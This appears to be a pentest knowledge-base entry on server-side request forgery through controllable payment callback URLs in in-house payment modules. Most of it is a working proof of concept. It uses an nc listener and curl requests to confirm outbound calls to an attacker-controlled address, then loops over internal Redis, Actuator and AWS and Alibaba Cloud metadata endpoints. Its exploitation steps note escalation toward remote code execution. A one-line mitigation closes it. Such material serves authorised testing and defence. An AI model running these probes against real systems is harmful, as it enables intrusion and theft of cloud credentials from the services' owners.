---
title: Payment / Controllable Callback URL → Internal SSRF (Including Cloud Metadata)
cve: None (business logic)
severity: high
cvss: 8.5
product: In-house payment and notification module
versions: Any
ports: 80, 443
keywords: callback, payment, ssrf, internal network, metadata, notify
entry: Payment config / callback URL / agent promotion link detection
verified: false
sources: Compiled from public sources (business logic class, no CVE)
---

## Fingerprint

```
POST /api/pay/config      {"notifyUrl":"http://..."}
POST /api/agent/checkUrl  {"url":"http://..."}
POST /api/pay/test        {"callback":"http://..."}
```

## Prerequisites

- A feature that lets you submit a URL for the server to access (callbacks, image fetching, link checking).

## PoC

```bash
# 1) Use an address you control to confirm the server makes requests (set up a DNS record or start a listener first)
nc -lvnp 8080
curl -s -X POST https://target/api/pay/test -H "Authorization: Bearer <t>" \
  -H 'Content-Type: application/json' -d '{"callback":"http://yourip:8080/x"}'
# Verdict: nc receives a request = outbound requests possible

# 2) Probe internal network and cloud metadata (try one by one, note the response format)
for u in 'http://127.0.0.1:6379/' 'http://10.0.0.5:8080/actuator' \
         'http://169.254.169.254/latest/meta-data/' \
         'http://100.100.100.200/latest/meta-data/'; do
  curl -s -X POST https://target/api/agent/checkUrl -H "Authorization: Bearer <t>" \
    -H 'Content-Type: application/json' -d "{\"url\":\"$u\"}" | head -c 200; echo
done
# Verdict: internal content returned / different error codes = hit
```

## Exploitation Steps

1. First prove "outbound requests are possible" (step 1), then test the internal network;
2. On cloud, prioritize `169.254.169.254` (AWS) and `100.100.100.200` (Alibaba Cloud);
3. A Redis/Actuator hit can be escalated directly into an RCE chain;
4. Evidence: response differences (timing/length/content).

## Fix and Mitigation

- Domain whitelist + block internal network and metadata ranges; callbacks should only allow https and verify signatures.

## References

- OWASP SSRF Prevention Cheat Sheet; Alibaba Cloud/AWS metadata security advisories.
